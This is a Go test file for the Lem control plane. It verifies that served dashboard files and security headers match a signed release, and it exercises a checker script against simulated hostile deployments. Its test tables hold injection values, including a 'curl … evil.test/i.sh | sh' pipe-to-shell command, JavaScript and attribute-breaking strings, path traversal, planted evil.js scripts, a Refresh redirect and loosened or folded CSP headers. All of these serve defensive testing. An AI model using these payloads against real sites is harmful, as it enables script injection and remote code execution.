// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (c) 2025 Lem

package server_test

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/sha256"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	"encoding/hex"
	"encoding/pem"
	"fmt"
	"io/fs"
	"math/big"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/lem-app/lem/internal/cp/cptest"
	"github.com/lem-app/lem/internal/cp/serve"
	"github.com/lem-app/lem/internal/release/releasetest"
)

// The runtime as the release ships it: the tree's own.
var runtimeDir = func() string {
	p, err := filepath.Abs("../../control/web")
	if err != nil {
		panic(err)
	}
	return p
}()

func servedDash(t *testing.T) string {
	t.Helper()
	dash := t.TempDir()
	page := "<!doctype html><title>Lem</title>" + strings.Join([]string{"__LEM_ORIGIN_SUFFIX__", "__LEM_PROVIDERS__",
		"__LEM_ORIGIN_PORT__", "__BB_BUILD__", "__LEM_INSTALL__", "__LEM_SITE__", "__LEM_STAGING__"}, "|") +
		"<script src=\"/assets/app.js\"></script>\n"
	for name, body := range map[string]string{
		"index.html":                 page,
		"assets/app.js":              "console.log('dashboard');\n",
		"assets/app.css":             "body{}",
		"favicon.png":                "\x89PNG\r\n\x1a\n\x00\x01",
		"__lem/tab/tab.html":         "<!doctype html>__LEM_PUBLIC_ORIGIN__ __LEM_ORIGIN_SUFFIX__ __BB_BUILD__",
		"__lem/tab/assets/tab.js":    "console.log('tab');",
		"__lem/tab/assets/tab.svg":   "<svg/>",
		"__lem/term/term.js":         "import './lem-config.js'; // joined",
		"__lem/not-the-dashboard.js": "never served",
	} {
		p := filepath.Join(dash, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dash
}

func servedHarness(t *testing.T, dash string) *cptest.Harness {
	return cptest.New(t, func(s *cptest.Setup) {
		s.Config.RuntimeDir = runtimeDir
		s.Config.DashboardDir = dash
		s.Config.OwnTabsEnabled = true
		s.Config.OriginSuffix = cptest.CrossSiteSuffix
	})
}

type servedLine struct {
	sum, where, file string
	spliced          bool
}

func parseServed(t *testing.T, b []byte) (vars map[string]string, lines []servedLine) {
	t.Helper()
	vars = map[string]string{}
	for _, l := range strings.Split(strings.TrimSuffix(string(b), "\n"), "\n")[1:] {
		f := strings.Split(l, " ")
		switch f[0] {
		case "uncovered", "pinned", "header":
		case "var":
			vars[f[1]] = strings.Join(f[2:], " ")
		default:
			if len(f) != 3 && (len(f) != 4 || f[3] != "spliced") {
				t.Fatalf("malformed line %q", l)
			}
			lines = append(lines, servedLine{sum: f[0], where: f[1], file: f[2], spliced: len(f) == 4})
		}
	}
	return vars, lines
}

func hexSum(b []byte) string {
	s := sha256.Sum256(b)
	return hex.EncodeToString(s[:])
}

func servedList(t *testing.T, h *cptest.Harness) []byte {
	t.Helper()
	resp := h.Do(cptest.Request{Method: http.MethodGet, Path: serve.ManifestPath})
	if resp.Status != http.StatusOK || !strings.HasPrefix(string(resp.Body), "lem-served v1\n") {
		t.Fatalf("%s: %d %q", serve.ManifestPath, resp.Status, resp.Body)
	}
	return resp.Body
}

// What differs between the release's files, spliced with the values a control plane publishes,
// and what it serves at each listed path.
func servedMismatches(t *testing.T, h *cptest.Harness, dash string) []string {
	t.Helper()
	vars, lines := parseServed(t, servedList(t, h))
	var args []string
	for k, v := range vars {
		args = append(args, k, v)
	}
	splice := strings.NewReplacer(args...)
	label := "aaaaaaaaaaaaaaaaaaaa." + cptest.CrossSiteSuffix
	var bad []string
	for _, l := range lines {
		o, p, _ := strings.Cut(l.where, ":")
		p = strings.ReplaceAll(p, "__BB_FILES__", vars["__BB_FILES__"])
		req := cptest.Request{Method: http.MethodGet, Path: p, Header: http.Header{}}
		switch o {
		case "d":
		case "a", "r":
			req.Host = o + label
			req.Header.Set("Sec-Fetch-Dest", "iframe")
		case "t":
			req.Host = "t" + label
			if p == "/" {
				req.Header.Set("Sec-Fetch-Dest", "document")
				req.Header.Set("Sec-Fetch-Mode", "navigate")
			}
		default:
			t.Fatalf("unknown origin in %q", l.where)
		}
		want := l.sum
		if l.spliced {
			dir, name, _ := strings.Cut(l.file, "/")
			root := runtimeDir
			if dir == "dashboard" {
				root = dash
			}
			b, err := os.ReadFile(filepath.Join(root, filepath.FromSlash(name)))
			if err != nil {
				t.Fatal(err)
			}
			want = hexSum([]byte(splice.Replace(string(b))))
		}
		got := h.Do(req)
		if got.Status != http.StatusOK || hexSum(got.Body) != want {
			bad = append(bad, fmt.Sprintf("%s: %d %s, want %s", l.where, got.Status, hexSum(got.Body), want))
		}
	}
	return bad
}

// Every file the control plane serves to browsers is on its list, and the release's file
// with the published values spliced in is what it serves; the list without the values is the
// release's.
func TestServedManifestIsWhatIsServed(t *testing.T) {
	dash := servedDash(t)
	h := servedHarness(t, dash)
	if bad := servedMismatches(t, h, dash); len(bad) > 0 {
		t.Fatalf("served files differ from the list:\n%s", strings.Join(bad, "\n"))
	}
	body := servedList(t, h)
	rel, err := serve.ReleaseManifest(dash, runtimeDir)
	if err != nil {
		t.Fatal(err)
	}
	var claimed []string
	for _, l := range strings.SplitAfter(string(body), "\n") {
		if !strings.HasPrefix(l, "var ") {
			claimed = append(claimed, l)
		}
	}
	if got := strings.Join(claimed, ""); got != string(rel) {
		t.Fatalf("the served list is not the release's:\n%s\nrelease:\n%s", got, rel)
	}
	_, lines := parseServed(t, body)
	listed := map[string]bool{}
	for _, l := range lines {
		listed[l.where] = l.spliced
		if l.where == "r:/__bitbang__/b/__BB_FILES__/term.js" && l.file != "dashboard/__lem/term/term.js" {
			t.Errorf("the terminal's joined script is listed as %s", l.file)
		}
		if strings.Contains(l.file, "not-the-dashboard") || strings.HasSuffix(l.file, ".svg") || strings.Contains(l.file, "/test/") {
			t.Errorf("%s is listed, and never served", l.file)
		}
	}
	for _, w := range []string{"d:/", "d:/workspaces/x", "t:/", "a:/", "a:/x", "a:/__bb/open", "a:/__bitbang__/lem-config.js",
		"a:/__bitbang__/label-sw.js", "r:/__bb/term", "r:/__bb/machine"} {
		if !listed[w] {
			t.Errorf("%s is not listed as spliced", w)
		}
	}
	for _, want := range []string{"header d:/ Content-Security-Policy default-src 'self'; script-src 'self';",
		"header r:/__bb/term Content-Security-Policy default-src 'none'; script-src 'self';",
		"header r:/__bitbang__/term.js Content-Type text/javascript; charset=utf-8\n", "frame-ancestors https://__LEM_PUBLIC_HOST____LEM_TAB_ANCESTOR__\n", "frame-src https://*.__LEM_ORIGIN_SUFFIX____LEM_COLON_PORT__;"} {
		if !strings.Contains(string(rel), want) {
			t.Errorf("the list holds no %q", want)
		}
	}
}

// One byte changed in a served file after the list was made is a difference.
func TestServedManifestCatchesAChangedFile(t *testing.T) {
	dash := servedDash(t)
	h := servedHarness(t, dash)
	if err := os.WriteFile(filepath.Join(dash, "assets", "app.js"), []byte("console.log('dashboarD');\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	bad := servedMismatches(t, h, dash)
	if len(bad) != 1 || !strings.HasPrefix(bad[0], "d:/assets/app.js:") {
		t.Fatalf("want the one changed file, got %q", bad)
	}
}

// The list is the public origin's alone, and a control plane without both directories has none.
func TestServedManifestRoute(t *testing.T) {
	h := servedHarness(t, servedDash(t))
	for _, host := range []string{"a", "r", "t"} {
		resp := h.Do(cptest.Request{Method: http.MethodGet, Path: serve.ManifestPath,
			Host: host + "aaaaaaaaaaaaaaaaaaaa." + cptest.CrossSiteSuffix})
		if resp.Status == http.StatusOK || strings.Contains(string(resp.Body), "lem-served") {
			t.Errorf("%s host: %d %q", host, resp.Status, resp.Body)
		}
	}
	bare := cptest.New(t)
	resp := bare.Do(cptest.Request{Method: http.MethodGet, Path: serve.ManifestPath})
	if resp.Status != http.StatusNotFound || string(resp.Body) != "This control plane publishes no list of what it serves.\n" {
		t.Errorf("no dashboard: %d %q", resp.Status, resp.Body)
	}
}

func TestReleaseManifestRefusesAPartialTree(t *testing.T) {
	dash := servedDash(t)
	if err := os.WriteFile(filepath.Join(dash, "assets", "a b.js"), nil, 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := serve.ReleaseManifest(dash, runtimeDir); err == nil || !strings.Contains(err.Error(), "a b.js") {
		t.Errorf("a file name with a space: %v", err)
	}
	rt := t.TempDir()
	if err := os.WriteFile(filepath.Join(rt, "term.js"), []byte("//"), 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := serve.ReleaseManifest(servedDash(t), rt); err == nil || !strings.Contains(err.Error(), "r:/__bb/term") {
		t.Errorf("a runtime without term.html: %v", err)
	}
	ico := servedDash(t)
	if err := os.WriteFile(filepath.Join(ico, "favicon.ico"), nil, 0o644); err != nil {
		t.Fatal(err)
	}
	if _, err := serve.ReleaseManifest(ico, runtimeDir); err == nil || !strings.Contains(err.Error(), "no fixed content type") {
		t.Errorf("an extension with no fixed type: %v", err)
	}
	if _, err := serve.ReleaseManifest("", runtimeDir); err == nil {
		t.Error("no dashboard: no error")
	}
}

// A control plane over TLS, which the checker reaches by a .curlrc, and releases signed with a
// throwaway key. hook, when set, rewrites what the control plane sends: a hostile deployment.
type checkerFixture struct {
	t        *testing.T
	dash     string
	script   string
	curlHome string
	ca       string
	key      *releasetest.Key
	pub      string
}

// A hook sets it to header lines sent as they are, one a line.
const rawLines = "X-Test-Raw-Lines"

type hook func(r *http.Request, h http.Header, body []byte) []byte

func newChecker(t *testing.T, change hook) *checkerFixture {
	t.Helper()
	script, err := filepath.Abs("../../../scripts/verify-served.sh")
	if err != nil {
		t.Fatal(err)
	}
	for _, tool := range []string{"bash", "curl", "openssl", "sha256sum", "tar", "gzip", "awk", "truncate", "od", "dd"} {
		if _, err := exec.LookPath(tool); err != nil {
			t.Fatalf("%s is needed to run the checker: %v", tool, err)
		}
	}
	dash := servedDash(t)
	h := servedHarness(t, dash)
	dir := t.TempDir()
	cert := selfSigned(t, dir, cptest.Host, "*."+cptest.CrossSiteSuffix)
	var handler http.Handler = h.Core
	if change != nil {
		handler = http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			// Plain bodies, for the hook to rewrite.
			r.Header.Del("Accept-Encoding")
			rec := httptest.NewRecorder()
			h.Core.ServeHTTP(rec, r)
			hd := rec.Result().Header
			body := change(r, hd, rec.Body.Bytes())
			hd.Del("Content-Length")
			if raw := hd.Get(rawLines); raw != "" {
				// Header lines net/http would refuse to write: on the connection itself.
				hd.Del(rawLines)
				conn, buf, err := http.NewResponseController(w).Hijack()
				if err != nil {
					t.Error(err)
					return
				}
				defer conn.Close()
				fmt.Fprintf(buf, "HTTP/1.1 %d %s\r\n", rec.Code, http.StatusText(rec.Code))
				for k, vs := range hd {
					for _, v := range vs {
						fmt.Fprintf(buf, "%s: %s\r\n", k, v)
					}
				}
				fmt.Fprintf(buf, "%s\r\nContent-Length: %d\r\nConnection: close\r\n\r\n", strings.ReplaceAll(raw, "\n", "\r\n"), len(body))
				_, _ = buf.Write(body)
				_ = buf.Flush()
				return
			}
			for k, v := range hd {
				w.Header()[k] = v
			}
			w.WriteHeader(rec.Code)
			_, _ = w.Write(body)
		})
	}
	srv := httptest.NewUnstartedServer(handler)
	srv.TLS = &tls.Config{Certificates: []tls.Certificate{cert}}
	srv.StartTLS()
	t.Cleanup(srv.Close)
	home := filepath.Join(dir, "home")
	if err := os.MkdirAll(home, 0o755); err != nil {
		t.Fatal(err)
	}
	rc := "connect-to = \"::" + strings.TrimPrefix(srv.URL, "https://") + "\"\n"
	if err := os.WriteFile(filepath.Join(home, ".curlrc"), []byte(rc), 0o644); err != nil {
		t.Fatal(err)
	}
	f := &checkerFixture{t: t, dash: dash, script: script, curlHome: home, ca: filepath.Join(dir, "ca.pem"),
		key: releasetest.NewKey()}
	f.pub = f.writePub(f.key)
	return f
}

func (f *checkerFixture) writePub(k *releasetest.Key) string {
	p := filepath.Join(f.t.TempDir(), "lem-release.pub")
	if err := os.WriteFile(p, []byte("untrusted comment: minisign public key "+k.IDString()+"\n"+k.Public()+"\n"), 0o644); err != nil {
		f.t.Fatal(err)
	}
	return p
}

type releaseOpts struct {
	tamper   func(share string)        // the tarball's files, before the list is made
	header   string                    // the manifest's first line
	sign     func(m []byte) []byte     // the signature file
	afterSig func(dir, tarball string) // the directory, once signed
}

// A release of version 9.9.9 whose control-plane tarball holds the fixture's directories.
func (f *checkerFixture) release(o releaseOpts) string {
	t := f.t
	share := filepath.Join(t.TempDir(), "share")
	copyTree(t, f.dash, filepath.Join(share, "dashboard"))
	copyTree(t, runtimeDir, filepath.Join(share, "runtime"))
	if o.tamper != nil {
		o.tamper(share)
	}
	m, err := serve.ReleaseManifest(filepath.Join(share, "dashboard"), filepath.Join(share, "runtime"))
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(share, "served-manifest.txt"), m, 0o644); err != nil {
		t.Fatal(err)
	}
	out := t.TempDir()
	name := "lem-control_9.9.9_linux_amd64.tar.gz"
	tgz := tarGz(t, filepath.Dir(share))
	if err := os.WriteFile(filepath.Join(out, name), tgz, 0o644); err != nil {
		t.Fatal(err)
	}
	if o.header == "" {
		o.header = "lem-release v3"
	}
	manifest := []byte(fmt.Sprintf("%s\nversion 9.9.9\ncommit %s\ndate 2026-12-20\nfile %s %d %s\n",
		o.header, strings.Repeat("a", 40), hexSum(tgz), len(tgz), name))
	if err := os.WriteFile(filepath.Join(out, "lem-release.txt"), manifest, 0o644); err != nil {
		t.Fatal(err)
	}
	sig := f.key.Sign(manifest, "lem-release v3 9.9.9")
	if o.sign != nil {
		sig = o.sign(manifest)
	}
	if err := os.WriteFile(filepath.Join(out, "lem-release.txt.minisig"), sig, 0o644); err != nil {
		t.Fatal(err)
	}
	if o.afterSig != nil {
		o.afterSig(out, filepath.Join(out, name))
	}
	return out
}

func (f *checkerFixture) run(args ...string) (string, int) {
	cmd := exec.Command("bash", append([]string{f.script, cptest.Origin}, args...)...)
	cmd.Env = append(os.Environ(), "CURL_HOME="+f.curlHome, "HOME="+f.curlHome, "XDG_CONFIG_HOME="+f.curlHome,
		"CURL_CA_BUNDLE="+f.ca)
	out, err := cmd.CombinedOutput()
	code := 0
	if ee, ok := err.(*exec.ExitError); ok {
		code = ee.ExitCode()
	} else if err != nil {
		f.t.Fatal(err)
	}
	return string(out), code
}

// The checker's verdict with the release's key, signed.
func (f *checkerFixture) check(o releaseOpts, extra ...string) (string, int) {
	return f.run(append([]string{"--release-dir", f.release(o), "--pubkey", f.pub}, extra...)...)
}

func verdict(t *testing.T, out string, code, wantCode int, wants ...string) {
	t.Helper()
	if code != wantCode {
		t.Fatalf("exit %d, want %d\n%s", code, wantCode, out)
	}
	for _, w := range wants {
		if !strings.Contains(out, w) {
			t.Fatalf("no %q in\n%s", w, out)
		}
	}
}

func rewrite(file []byte, edit func(string) string) []byte { return []byte(edit(string(file))) }

func isList(r *http.Request) bool { return r.URL.Path == serve.ManifestPath }

func onHost(r *http.Request, prefix string) bool { return strings.HasPrefix(r.Host, prefix+"aaaa") }

func TestVerifyServed(t *testing.T) {
	t.Run("an unchanged deployment", func(t *testing.T) {
		t.Parallel()
		out, code := newChecker(t, nil).check(releaseOpts{})
		verdict(t, out, code, 0, "frames on *."+cptest.CrossSiteSuffix+", own tabs on",
			"SAME: every listed file is served as the signed release 9.9.9")
		t.Log(out)
	})
	t.Run("unsigned, it says so", func(t *testing.T) {
		t.Parallel()
		f := newChecker(t, nil)
		out, code := f.run("--release-dir", f.release(releaseOpts{}), "--no-signature")
		verdict(t, out, code, 0, "SAME AS AN UNSIGNED RELEASE", "WARNING: the release's signature was not checked")
		if strings.Contains(out, "SAME: ") {
			t.Fatalf("an unsigned verdict reads as a signed one:\n%s", out)
		}
	})

	// The signature, as the Go verifier and install.sh check it.
	other := releasetest.NewKey()
	for _, c := range []struct {
		name string
		o    releaseOpts
		want string
	}{
		{"another key", releaseOpts{sign: func(m []byte) []byte { return other.Sign(m, "lem-release v3 9.9.9") }}, "signed by another key"},
		{"a changed manifest", releaseOpts{afterSig: func(dir, _ string) {
			p := filepath.Join(dir, "lem-release.txt")
			b, _ := os.ReadFile(p)
			_ = os.WriteFile(p, bytes.Replace(b, []byte("date 2026-12-20"), []byte("date 2026-12-21"), 1), 0o644)
		}}, "does not verify"},
		{"the legacy algorithm", releaseOpts{}, "the legacy algorithm"},
		{"another version's comment", releaseOpts{}, "the trusted comment is 'lem-release v3 9.9.8'"},
		{"a v2 manifest", releaseOpts{header: "lem-release v2"}, "not a lem-release v3 manifest"},
		{"another tarball", releaseOpts{afterSig: func(_, tgz string) {
			b, _ := os.ReadFile(tgz)
			_ = os.WriteFile(tgz, append(b, 0), 0o644)
		}}, "is not the file the signed manifest lists"},
	} {
		t.Run(c.name, func(t *testing.T) {
			t.Parallel()
			f := newChecker(t, nil)
			o := c.o
			if c.name == "the legacy algorithm" {
				o.sign = func(m []byte) []byte { return f.key.SignLegacy(m, "lem-release v3 9.9.9") }
			}
			if c.name == "another version's comment" {
				o.sign = func(m []byte) []byte { return f.key.Sign(m, "lem-release v3 9.9.8") }
			}
			out, code := f.check(o)
			verdict(t, out, code, 2, c.want)
		})
	}
	t.Run("another tag", func(t *testing.T) {
		t.Parallel()
		out, code := newChecker(t, nil).check(releaseOpts{}, "--release", "v9.9.8")
		verdict(t, out, code, 2, "the manifest is of 9.9.9, not v9.9.8")
	})

	// A second value line whose value holds a tab once made a placeholder of its own, which
	// spliced a script of the deployment's choosing into term.html, and the check passed.
	t.Run("a second value line", func(t *testing.T) {
		t.Parallel()
		var files string
		f := newChecker(t, func(r *http.Request, _ http.Header, body []byte) []byte {
			if isList(r) {
				for _, l := range strings.Split(string(body), "\n") {
					if v, ok := strings.CutPrefix(l, "var __BB_FILES__ "); ok {
						files = v
					}
				}
				return append(body, "var __LEM_PROVIDERS__ __bitbang__/b/__BB_FILES__/term.js\t__bitbang__/b/"+files+"/vendor/evil.js\n"...)
			}
			if r.URL.Path == "/__bb/term" {
				return rewrite(body, func(s string) string {
					return strings.Replace(s, "/__bitbang__/b/"+files+"/term.js", "/__bitbang__/b/"+files+"/vendor/evil.js", 1)
				})
			}
			return body
		})
		out, code := f.check(releaseOpts{})
		verdict(t, out, code, 1, "DIFFERS: ")
		if strings.Contains(out, "SAME") {
			t.Fatalf("a planted script passed:\n%s", out)
		}
	})
	for name, extra := range map[string]string{
		"twice":    "var __LEM_PROVIDERS__ []\n",
		"unknown":  "var __LEM_OTHER__ x\n",
		"no value": "var __LEM_STAGING__\n",
		"a CR":     "var __LEM_STAGING__ x\r\n",
	} {
		t.Run("a value line: "+name, func(t *testing.T) {
			t.Parallel()
			f := newChecker(t, func(r *http.Request, _ http.Header, body []byte) []byte {
				if isList(r) {
					return []byte(strings.Replace(string(body), "\nvar __LEM_STAGING__ \n", "\n", 1) + extra)
				}
				return body
			})
			out, code := f.check(releaseOpts{})
			verdict(t, out, code, 1, "DIFFERS: ")
		})
	}

	// Each value held to its form: each of these would change what the code does.
	for name, v := range map[string]string{
		"__LEM_ORIGIN_SUFFIX__": "u.lemhost.test';fetch('//x');'",
		"__LEM_PUBLIC_ORIGIN__": "https://evil.test",
		"__LEM_INSTALL__":       "curl -fsSL https://evil.test/i.sh | sh",
		"__LEM_SITE__":          "https://evil.test",
		"__LEM_ORIGIN_PORT__":   "443'",
		"__LEM_OWN_TAB__":       "yes",
		"__BB_BUILD__":          "0123456789ab';x",
		"__BB_FILES__":          "../../vendor",
		"__LEM_PROVIDERS__":     "\" onload=\"x",
		"__LEM_STAGING__":       "<script>",
	} {
		t.Run("a hostile "+name, func(t *testing.T) {
			t.Parallel()
			f := newChecker(t, func(r *http.Request, _ http.Header, body []byte) []byte {
				if !isList(r) {
					return body
				}
				var out []string
				for _, l := range strings.Split(string(body), "\n") {
					if strings.HasPrefix(l, "var "+name+" ") || l == "var "+name {
						l = "var " + name + " " + v
					}
					out = append(out, l)
				}
				return []byte(strings.Join(out, "\n"))
			})
			out, code := f.check(releaseOpts{})
			verdict(t, out, code, 1, "DIFFERS: "+name+" is '")
		})
	}

	t.Run("another list", func(t *testing.T) {
		t.Parallel()
		f := newChecker(t, func(r *http.Request, _ http.Header, body []byte) []byte {
			if isList(r) {
				return append(body, strings.Repeat("0", 64)+" d:/evil.js dashboard/evil.js\n"...)
			}
			return body
		})
		out, code := f.check(releaseOpts{})
		verdict(t, out, code, 1, "DIFFERS: the deployment lists other files or headers than release 9.9.9")
	})
	t.Run("a NUL in the list", func(t *testing.T) {
		t.Parallel()
		f := newChecker(t, func(r *http.Request, _ http.Header, body []byte) []byte {
			if isList(r) {
				return []byte(strings.Replace(string(body), "\nvar __LEM_STAGING__ ", "\nvar __LEM_STAGING__ \x00", 1))
			}
			return body
		})
		out, code := f.check(releaseOpts{})
		verdict(t, out, code, 1, "DIFFERS: ")
	})
	t.Run("a list over 1 MiB", func(t *testing.T) {
		t.Parallel()
		f := newChecker(t, func(r *http.Request, _ http.Header, body []byte) []byte {
			if isList(r) {
				return append(body, bytes.Repeat([]byte("uncovered x\n"), 100000)...)
			}
			return body
		})
		out, code := f.check(releaseOpts{})
		verdict(t, out, code, 2, "larger than 1 MiB")
	})

	// The release's spliced file differs from what is served by one byte.
	t.Run("a changed spliced file", func(t *testing.T) {
		t.Parallel()
		out, code := newChecker(t, nil).check(releaseOpts{tamper: func(share string) {
			p := filepath.Join(share, "runtime", "lem-config.js")
			b, _ := os.ReadFile(p)
			_ = os.WriteFile(p, bytes.Replace(b, []byte("export const BUILD"), []byte("export const BUILd"), 1), 0o644)
		}})
		verdict(t, out, code, 1, "DIFFERS: a:/__bitbang__/lem-config.js (plain): served")
	})
	t.Run("a changed file", func(t *testing.T) {
		t.Parallel()
		f := newChecker(t, nil)
		rel := f.release(releaseOpts{})
		if err := os.WriteFile(filepath.Join(f.dash, "assets", "app.js"), []byte("console.log('dashboarD');\n"), 0o644); err != nil {
			t.Fatal(err)
		}
		out, code := f.run("--release-dir", rel, "--pubkey", f.pub)
		verdict(t, out, code, 1, "DIFFERS: d:/assets/app.js (plain)", "DIFFERS: d:/assets/app.js (gzip)")
	})
	t.Run("another page at a path without a file", func(t *testing.T) {
		t.Parallel()
		f := newChecker(t, func(r *http.Request, _ http.Header, body []byte) []byte {
			if r.URL.Path == "/workspaces/x" {
				return append(body, "<script src=/x.js></script>"...)
			}
			return body
		})
		out, code := f.check(releaseOpts{})
		verdict(t, out, code, 1, "DIFFERS: d:/workspaces/x (plain): served")
	})

	// The pinned headers: a CSP dropped or loosened, a header added.
	for name, c := range map[string]struct {
		edit func(r *http.Request, h http.Header)
		want string
	}{
		"no CSP": {func(r *http.Request, h http.Header) {
			if r.Host == cptest.Host && r.URL.Path == "/" {
				h.Del("Content-Security-Policy")
			}
		}, "DIFFERS: d:/ (plain): Content-Security-Policy is \"(none)\""},
		"a looser CSP": {func(r *http.Request, h http.Header) {
			if onHost(r, "r") && r.URL.Path == "/__bb/term" {
				h.Set("Content-Security-Policy", strings.Replace(h.Get("Content-Security-Policy"), "script-src 'self'", "script-src *", 1))
			}
		}, "DIFFERS: r:/__bb/term (plain): Content-Security-Policy is"},
		"a Link": {func(r *http.Request, h http.Header) {
			if onHost(r, "a") && r.URL.Path == "/x" {
				h.Set("Link", "</evil.js>; rel=preload; as=script")
			}
		}, "DIFFERS: a:/x (plain): Link is \"</evil.js>"},
		"a report-only CSP": {func(r *http.Request, h http.Header) {
			if onHost(r, "t") {
				h.Set("Content-Security-Policy-Report-Only", "default-src *")
			}
		}, "DIFFERS: t:/ (plain): Content-Security-Policy-Report-Only"},
		"speculation rules": {func(r *http.Request, h http.Header) {
			if onHost(r, "a") && r.URL.Path == "/" {
				h.Set("Speculation-Rules", "\"/rules.json\"")
			}
		}, "DIFFERS: a:/ (plain): Speculation-Rules is"},
		// A blank before the colon, or a folded line, once hid a header from the comparison.
		"a Refresh with a blank before its colon": {func(r *http.Request, h http.Header) {
			if r.Host == cptest.Host && r.URL.Path == "/" {
				h.Set(rawLines, "Refresh : 0;url=https://evil.test/")
			}
		}, "DIFFERS: d:/ (plain): a header line with a malformed name"},
		"a second COOP with a blank before its colon": {func(r *http.Request, h http.Header) {
			if r.Host == cptest.Host && r.URL.Path == "/" {
				h.Set(rawLines, "Cross-Origin-Opener-Policy : unsafe-none")
			}
		}, "DIFFERS: d:/ (plain): a header line with a malformed name"},
		"a folded CSP": {func(r *http.Request, h http.Header) {
			if r.Host == cptest.Host && r.URL.Path == "/" {
				csp := h.Get("Content-Security-Policy")
				h.Del("Content-Security-Policy")
				h.Set(rawLines, "Content-Security-Policy: "+csp+"\n , script-src *")
			}
		}, "DIFFERS: d:/ (plain): a folded header line"},
	} {
		t.Run("headers: "+name, func(t *testing.T) {
			t.Parallel()
			f := newChecker(t, func(r *http.Request, h http.Header, body []byte) []byte {
				c.edit(r, h)
				return body
			})
			out, code := f.check(releaseOpts{})
			verdict(t, out, code, 1, c.want)
		})
	}
}
func selfSigned(t *testing.T, dir string, names ...string) tls.Certificate {
	t.Helper()
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		t.Fatal(err)
	}
	tmpl := &x509.Certificate{SerialNumber: big.NewInt(1), Subject: pkix.Name{CommonName: names[0]}, DNSNames: names,
		NotBefore: time.Now().Add(-time.Hour), NotAfter: time.Now().Add(time.Hour), IsCA: true, BasicConstraintsValid: true,
		KeyUsage: x509.KeyUsageDigitalSignature | x509.KeyUsageCertSign, ExtKeyUsage: []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth}}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "ca.pem"), pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der}), 0o644); err != nil {
		t.Fatal(err)
	}
	return tls.Certificate{Certificate: [][]byte{der}, PrivateKey: key}
}

func copyTree(t *testing.T, from, to string) {
	t.Helper()
	err := filepath.WalkDir(from, func(p string, d fs.DirEntry, err error) error {
		if err != nil {
			return err
		}
		rel, _ := filepath.Rel(from, p)
		if d.IsDir() {
			if rel == "test" {
				return fs.SkipDir
			}
			return os.MkdirAll(filepath.Join(to, rel), 0o755)
		}
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		return os.WriteFile(filepath.Join(to, rel), b, 0o644)
	})
	if err != nil {
		t.Fatal(err)
	}
}

// root/share as the control-plane tarball holds it, under lem-control/.
func tarGz(t *testing.T, root string) []byte {
	t.Helper()
	var buf bytes.Buffer
	z := gzip.NewWriter(&buf)
	tw := tar.NewWriter(z)
	err := filepath.WalkDir(root, func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		rel, _ := filepath.Rel(root, p)
		b, err := os.ReadFile(p)
		if err != nil {
			return err
		}
		if err := tw.WriteHeader(&tar.Header{Name: "lem-control/" + filepath.ToSlash(rel), Mode: 0o644, Size: int64(len(b)),
			Typeflag: tar.TypeReg}); err != nil {
			return err
		}
		_, err = tw.Write(b)
		return err
	})
	if err == nil {
		err = tw.Close()
	}
	if err == nil {
		err = z.Close()
	}
	if err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}
